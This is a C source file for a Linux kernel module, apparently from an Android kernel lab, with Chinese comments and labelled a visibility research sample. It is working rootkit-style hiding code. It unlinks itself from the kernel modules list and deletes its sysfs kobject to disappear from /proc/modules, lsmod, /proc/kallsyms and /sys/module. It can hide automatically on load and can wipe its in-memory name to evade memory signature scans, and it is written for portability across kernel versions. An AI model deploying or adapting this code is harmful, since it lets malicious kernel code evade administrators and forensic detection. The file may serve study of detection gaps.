// SPDX-License-Identifier: GPL-2.0
/*
 * modhide.c - 可加载内核模块的可见性控制研究样本
 *
 * 覆盖的枚举通道：
 *   /proc/modules    <- modules 链表（list_head 摘除，seq_file 不再遍历到）
 *   /sys/module/X    <- module kobject（kobject_del 移除 sysfs 目录与 kset 成员）
 *   /proc/kallsyms   <- kallsyms 的模块符号遍历同样走 modules 链表，随之消失
 *   lsmod            <- /proc/modules 的格式化包装
 *
 * 设计约束（这几条决定了跨内核版本的可用性）：
 *   1. 不调用 kallsyms_lookup_name()：5.7 起未导出，GKI 上拿不到；
 *   2. 不引用 static 符号 module_kset：CONFIG_KALLSYMS_ALL=n 时它不在 kallsyms 里；
 *   3. 布局先按目标内核头编译期绑定，再用双向链表自校验确认偏移正确；
 *      /proc/modules 侧校验不过时退化为结构内扫描，kobject 侧校验不过直接
 *      返回 -ENOENT（宁可不隐藏，也不误删链上别人的节点）。
 *
 * 已知边界（见 REPORT.md 的通道矩阵）：/proc/vmallocinfo、dmesg、设备节点
 * 与内核内存扫描不在本文件处理范围内。
 */

#include <linux/capability.h>
#include <linux/fs.h>
#include <linux/init.h>
#include <linux/kernel.h>
#include <linux/kobject.h>
#include <linux/list.h>
#include <linux/miscdevice.h>
#include <linux/module.h>
#include <linux/mutex.h>
#include <linux/string.h>
#include <linux/uaccess.h>
#include <linux/version.h>

#include "modhide.h"

#define MH_TAG "modhide: "

struct mh_state {
	struct mutex lock;
	bool hidden;
	bool name_scrubbed;
	u64 list_node;		/* 本模块 list_head 的地址 */
	u64 list_prev;		/* 摘除前的两个邻居，恢复时校验 */
	u64 list_next;
	u64 kobj;		/* 本模块 kobject 的地址 */
	u64 kobj_parent;	/* kobject_del 会清空 kobj->parent，先存一份 */
	char name_copy[MODULE_NAME_LEN];
};

static struct mh_state mh = {
	.lock = __MUTEX_INITIALIZER(mh.lock),
};

static bool mh_hide_on_load;
module_param_named(hide_on_load, mh_hide_on_load, bool, 0400);
MODULE_PARM_DESC(hide_on_load,
		 "Hide the module right after init; the device node stays usable");

static inline bool mh_kptr(u64 p)
{
#if BITS_PER_LONG == 64
	return p >= 0xffff000000000000ULL;
#else
	return p >= 0xc0000000UL;
#endif
}

/* ------------------------------------------------------------------ */
/* modules 链表：定位 list_head 成员                                    */
/* ------------------------------------------------------------------ */

/* 编译期偏移自校验：前后邻居必须互指回本节点，否则说明布局假设不成立。 */
static int mh_probe_list(struct module *mod, u64 *out)
{
	struct list_head *lh = &mod->list;
	struct list_head *next = lh->next;
	struct list_head *prev = lh->prev;

	if (!mh_kptr((u64)next) || !mh_kptr((u64)prev))
		return -ENOENT;
	if (next->prev != lh || prev->next != lh)
		return -ENOENT;
	*out = (u64)lh;
	return 0;
}

/*
 * 兜底扫描：只读 struct module 自身占用的内存，以及链表节点指向的
 * 地址（modules 头或其它模块的 list_head），不 deref 结构里其它指针。
 */
static int mh_scan_list(struct module *mod, u64 *out)
{
	u64 base = (u64)mod;
	u64 off;

	for (off = 0; off + sizeof(struct list_head) <= sizeof(struct module);
	     off += sizeof(void *)) {
		struct list_head *lh = (struct list_head *)(base + off);
		struct list_head *next = lh->next;
		struct list_head *prev = lh->prev;
		struct list_head *cur;
		int steps = 0;

		if (!mh_kptr((u64)next) || !mh_kptr((u64)prev))
			continue;
		if (next->prev != lh || prev->next != lh)
			continue;
		/* 沿 next 走几步，节点必须仍落在内核地址空间。 */
		for (cur = next; cur != lh && steps < 8; steps++) {
			if (!mh_kptr((u64)cur->next))
				break;
			cur = cur->next;
		}
		if (steps == 8)
			continue;
		*out = (u64)lh;
		return 0;
	}
	return -ENOENT;
}

static int mh_resolve_list(struct module *mod, u64 *out)
{
	int ret = mh_probe_list(mod, out);

	if (!ret)
		return 0;
	return mh_scan_list(mod, out);
}

/* ------------------------------------------------------------------ */
/* sysfs：定位 module kobject                                          */
/* ------------------------------------------------------------------ */

/*
 * module kobject 的判定条件：
 *   kobj->name        == mod->name
 *   kobj->kset->kobj.name == "module"    （module_kset 由 kset_create_and_add("module", ...) 创建）
 * 两个条件同时成立才认为偏移正确；不做结构扫描，避免把任意字段误当 kobject。
 */
static int mh_probe_kobj(struct module *mod, u64 *out, u64 *parent_out)
{
	struct kobject *k = &mod->mkobj.kobj;
	struct kset *kset = k->kset;
	const char *setname;

	if (!mh_kptr((u64)k->name) || !mh_kptr((u64)kset))
		return -ENOENT;
	if (!mh_kptr((u64)k->parent))
		return -ENOENT;
	if (strcmp(k->name, mod->name))
		return -ENOENT;
	if (!mh_kptr((u64)kset->kobj.name))
		return -ENOENT;
	setname = kset->kobj.name;
	if (strncmp(setname, "module", 6))
		return -ENOENT;

	*out = (u64)k;
	*parent_out = (u64)k->parent;
	return 0;
}

static int mh_resolve_kobj(struct module *mod, u64 *out, u64 *parent_out)
{
	return mh_probe_kobj(mod, out, parent_out);
}

/* ------------------------------------------------------------------ */
/* 隐藏 / 恢复                                                         */
/* ------------------------------------------------------------------ */

static void mh_unlink_list(u64 node)
{
	struct list_head *lh = (struct list_head *)node;
	struct list_head *prev = lh->prev;
	struct list_head *next = lh->next;

	mh.list_prev = (u64)prev;
	mh.list_next = (u64)next;
	next->prev = prev;
	prev->next = next;
	lh->next = lh;
	lh->prev = lh;
}

static int mh_relink_list(void)
{
	struct list_head *lh = (struct list_head *)mh.list_node;
	struct list_head *prev = (struct list_head *)mh.list_prev;
	struct list_head *next = (struct list_head *)mh.list_next;

	/*
	 * 隐藏期间若有别的模块加载/卸载，原邻居关系已经变了；
	 * 这时插回去会破坏链表，直接拒绝并保留隐藏状态。
	 */
	if (prev->next != next || next->prev != prev)
		return -EAGAIN;

	lh->next = next;
	lh->prev = prev;
	next->prev = lh;
	prev->next = lh;
	return 0;
}

static int mh_hide(bool scrub)
{
	u64 node = 0, kobj = 0, parent = 0;
	int ret;

	if (mh.hidden)
		return 0;

	ret = mh_resolve_list(THIS_MODULE, &node);
	if (ret) {
		pr_err(MH_TAG "modules list node not found (%d)\n", ret);
		return ret;
	}

	ret = mh_resolve_kobj(THIS_MODULE, &kobj, &parent);
	if (ret) {
		pr_err(MH_TAG "module kobject not found (%d); refusing to unlink\n",
		       ret);
		return ret;
	}

	mh.list_node = node;
	mh.kobj = kobj;
	mh.kobj_parent = parent;
	mh.name_scrubbed = false;

	/* sysfs 侧先摘：kobject_del() 内部会清空 kobj->parent 并对 parent 落引用。 */
	kobject_del((struct kobject *)kobj);

	/* 再摘 modules 链表。 */
	mh_unlink_list(node);

	/* 可选：抹掉 struct module 内联名字，降低内存特征命中率。
	 * kobject 的 name 是独立分配，不受影响，恢复时先写回再 kobject_add。 */
	if (scrub) {
		strscpy(mh.name_copy, THIS_MODULE->name, sizeof(mh.name_copy));
		memset(THIS_MODULE->name, 0, MODULE_NAME_LEN);
		mh.name_scrubbed = true;
	}

	mh.hidden = true;
	pr_debug(MH_TAG "hidden list=%px kobj=%px scrub=%d\n",
		 (void *)node, (void *)kobj, scrub);
	return 0;
}

static int mh_show(void)
{
	int ret;

	if (!mh.hidden)
		return 0;

	if (mh.name_scrubbed) {
		strscpy(THIS_MODULE->name, mh.name_copy, MODULE_NAME_LEN);
		mh.name_scrubbed = false;
	}

	ret = kobject_add((struct kobject *)mh.kobj,
			  (struct kobject *)mh.kobj_parent, NULL);
	if (ret && ret != -EEXIST)
		return ret;

	ret = mh_relink_list();
	if (ret)
		return ret;

	mh.hidden = false;
	return 0;
}

/* ------------------------------------------------------------------ */
/* 控制接口                                                            */
/* ------------------------------------------------------------------ */

static int mh_open(struct inode *inode, struct file *file)
{
	if (!capable(CAP_SYS_MODULE))
		return -EPERM;
	return 0;
}

static long mh_ioctl(struct file *file, unsigned int cmd, unsigned long arg)
{
	struct modhide_status st;
	struct modhide_opts op;
	long ret = 0;

	if (!capable(CAP_SYS_MODULE) && !capable(CAP_SYS_ADMIN))
		return -EPERM;

	if (mutex_lock_interruptible(&mh.lock))
		return -ERESTARTSYS;

	switch (cmd) {
	case MODHIDE_STATUS:
		memset(&st, 0, sizeof(st));
		st.version = MODHIDE_ABI_VERSION;
		st.hidden = mh.hidden;
		st.state = (__u32)THIS_MODULE->state;
		st.list_offset = mh.list_node ?
			(__u32)(mh.list_node - (u64)THIS_MODULE) : 0;
		st.kobj_offset = mh.kobj ?
			(__u32)(mh.kobj - (u64)THIS_MODULE) : 0;
		st.name_scrubbed = mh.name_scrubbed;
		if (copy_to_user((void __user *)arg, &st, sizeof(st)))
			ret = -EFAULT;
		break;
	case MODHIDE_HIDE:
		if (copy_from_user(&op, (void __user *)arg, sizeof(op))) {
			ret = -EFAULT;
			break;
		}
		if (op.flags & ~MODHIDE_F_ALL) {
			ret = -EINVAL;
			break;
		}
		ret = mh_hide(op.flags & MODHIDE_F_SCRUB_NAME);
		break;
	case MODHIDE_SHOW:
		ret = mh_show();
		break;
	default:
		ret = -ENOTTY;
	}

	mutex_unlock(&mh.lock);
	return ret;
}

static const struct file_operations mh_fops = {
	.owner = THIS_MODULE,
	.open = mh_open,
	.unlocked_ioctl = mh_ioctl,
#ifdef CONFIG_COMPAT
	.compat_ioctl = mh_ioctl,
#endif
	.llseek = no_llseek,
};

static struct miscdevice mh_device = {
	.minor = MISC_DYNAMIC_MINOR,
	.name = "modhide",
	.fops = &mh_fops,
	.mode = 0600,
};

static int __init modhide_init(void)
{
	int ret;

	ret = misc_register(&mh_device);
	if (ret) {
		pr_err(MH_TAG "misc_register failed: %d\n", ret);
		return ret;
	}

	if (mh_hide_on_load) {
		ret = mh_hide(true);
		if (ret) {
			misc_deregister(&mh_device);
			return ret;
		}
	}
	return 0;
}

static void __exit modhide_exit(void)
{
	/*
	 * 隐藏状态下 rmmod 按名字找不到本模块，正常流程是用户态先 SHOW；
	 * 这里再兜一次，覆盖 "show 失败后仍被卸载" 的异常路径。
	 */
	mh_show();
	misc_deregister(&mh_device);
}

module_init(modhide_init);
module_exit(modhide_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Module visibility control sample for module enumeration channel analysis");
MODULE_AUTHOR("android-kernel lab");
